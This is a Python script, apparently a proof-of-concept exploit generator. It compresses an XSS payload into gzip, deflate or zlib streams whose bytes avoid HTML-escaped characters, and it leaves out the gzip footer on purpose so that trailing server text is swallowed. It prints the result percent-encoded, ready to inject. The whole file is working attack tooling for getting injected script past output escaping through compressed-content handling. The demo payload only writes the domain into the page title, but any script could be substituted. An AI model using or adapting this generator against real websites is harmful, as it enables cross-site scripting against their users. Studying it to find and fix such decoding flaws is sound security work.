# Builds a gzip / raw-deflate / zlib stream of an HTML payload whose bytes avoid a forbidden set
# (default: the HTML-escaped bytes & < > " '). Brute-forces harmless padding until clean.
# Usage: gen_ce_payload.py gzip|deflate|zlib [forbidden-hex]  -> prints percent-encoded bytes
import sys, zlib, os, random, urllib.parse as u
import os as _os
PAYLOAD = b"<script>document.title='XSS:'+document.domain</script>" + b" " * int(_os.environ.get("BIGPAD", "0"))
kind = sys.argv[1]; bad = set(bytes.fromhex(sys.argv[2])) if len(sys.argv) > 2 else set(b"&<>\"'")
rnd = random.Random(1)
for attempt in range(200000):
    pad = bytes(rnd.choice(b"abcdefghijklmnopqrstuvwxyz") for _ in range(rnd.randint(0, 12)))
    html = PAYLOAD + b"<!--" + pad + b"-->"
    level = rnd.randint(1, 9); strat = rnd.choice([zlib.Z_DEFAULT_STRATEGY, zlib.Z_FIXED, zlib.Z_HUFFMAN_ONLY])
    co = zlib.compressobj(level, zlib.DEFLATED, -15, 9, strat); raw = co.compress(html) + co.flush()
    if kind == "gzip":
        stream = b"\x1f\x8b\x08\x00" + bytes(rnd.randrange(256) for _ in range(4)) + b"\x00\x03" + raw  # no footer: server's trailing text is skipped as "footer"
    elif kind == "deflate":
        stream = raw
    else:  # zlib with real adler32
        stream = b"\x78\x01" + raw + zlib.adler32(html).to_bytes(4, "big")
    if not (set(stream) & bad):
        assert zlib.decompress(raw, -15) == html
        sys.stderr.write(f"found after {attempt} tries: {len(stream)} bytes, level={level} strat={strat}\n")
        print(u.quote(stream, safe="")); break
else:
    sys.exit("no clean stream found")
